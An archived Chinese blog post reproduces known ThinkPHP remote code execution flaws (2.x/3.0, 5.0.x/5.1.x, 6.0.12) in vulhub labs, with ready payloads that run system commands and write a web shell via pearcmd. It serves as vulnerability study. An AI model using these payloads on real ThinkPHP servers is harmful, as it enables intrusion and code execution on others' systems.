---
title: ThinkPHP学习与漏洞分析
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/10/14/ThinkPHP%E5%AD%A6%E4%B9%A0%E4%B8%8E%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90
published_at: '2024-10-13'
archived_at: '2026-12-29'
category: 04-vuln-research
tags: []
summary: ThinkPHP的部署：我们需要下载composer来部署高版本ThinkPHP，且ThinkPHP6开始只能使用composer来部署 composer下载地址：https://getcomposer.org/Composer-Setup.exe
  安装：Composer 安装与使用 | 菜鸟教程 (runoob.co...
license: 版权归原作者所有
content_hash: sha256:50a1e85501981a20fb9e58887def0c7baf0161319b56f630498d7d2e9a0282e2
---

> **原文标题**：ThinkPHP学习与漏洞分析
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/10/14/ThinkPHP%E5%AD%A6%E4%B9%A0%E4%B8%8E%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90>
> **发布日期**：2024-10-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

#### ThinkPHP的部署：

我们需要下载composer来部署高版本ThinkPHP，且ThinkPHP6开始只能使用composer来部署

composer下载地址：<https://getcomposer.org/Composer-Setup.exe>

安装：[Composer 安装与使用 | 菜鸟教程 (runoob.com)](https://www.runoob.com/w3cnote/composer-install-and-usage.html)

#### 什么是ThinkPHP框架：

ThinkPHP，是为了简化企业级应用开发和敏捷WEB应用开发而诞生的开源轻量级PHP框架。ThinkPHP是一个快速、兼容而且简单的轻量级国产PHP开发框架，诞生于2006年初，原名FCS，2007年元旦正式更名为ThinkPHP，遵循Apache2开源协议发布，从Struts结构移植过来并做了改进和完善，同时也借鉴了国外很多优秀的框架和模式，使用面向对象的开发结构和MVC模式，融合了Struts的思想和TagLib（标签库）、RoR的ORM映射和ActiveRecord模式。ThinkPHP可以支持windows/Unix/Linux等服务器环境，正式版需要PHP5.0以上版本支持，支持MySql、PgSQL、Sqlite多种数据库以及PDO扩展，ThinkPHP框架本身没有什么特别模块要求，具体的应用系统运行环境要求视开发所涉及的模块。

#### ThinkPHP2.x/3.0 rce漏洞

在`/ThinkPHP/Mode/Lite/Dispatcher.class.php`中preg_replace的**/e**匹配模式

```php
$res = preg_replace('@(\w+)'.$depr.'([^'.$depr.'\/]+)@e', '$var[\'\\1\']="\\2";', implode($depr,$paths));
```

用户的输入会放在双引号中执行，导致任意命令执行

在线沙箱测试：[PHP Sandbox](https://onlinephp.io/)

![](./images/01.webp)

关于preg_replace的一些性质参考：

[深入研究preg_replace与代码执行 - 先知社区 (aliyun.com)](https://xz.aliyun.com/t/2557?time__1311=n4+xni0=G=i=0QDCD0Qxl1aDODg7nKa1dKFe4D)

漏洞利用

```perl
?s=index/index/name/${@print(eval($_GET[1]))}&1=system(%27whoami%27);
```

```ruby
?s=/index/index/name/$%7B@phpinfo()%7D
```

#### ThinkPHP5 5.0.22/5.1.29 rce漏洞

环境使用vulhub的漏洞环境5-rce

![](./images/02.webp)

漏洞复现

```sas
?s=index/\think\app/invokefunction&function=phpinfo&vars[0]=100
或
?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1
```

![](./images/03.webp)

```matlab
?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=whoami
```

![](./images/04.webp)

#### ThinkPHP5 5.0.23 rce漏洞

环境使用vulhub的漏洞环境 5.0.23-rce

![](./images/05.webp)

漏洞复现

```oxygene
http:/xxx/index.php?s=captcha

POST
_method=__construct&filter[]=system&method=get&server[REQUEST_METHOD]=ls
```

![](./images/06.webp)

#### ThinkPHP 6.0.12 rce漏洞

环境使用vulhub的漏洞环境 lang-rce

![](./images/07.webp)

漏洞复现

```awk
/?+config-create+/&lang=../../../../../../../../../../../usr/local/lib/php/pearcmd&/<?=phpinfo()?>+shell.php

/shell.php
```

注意：必须用bp传参，不然<>会被url编码而失效

错误的

![](./images/08.webp)

正确的

![](./images/09.webp)

![](./images/10.webp)
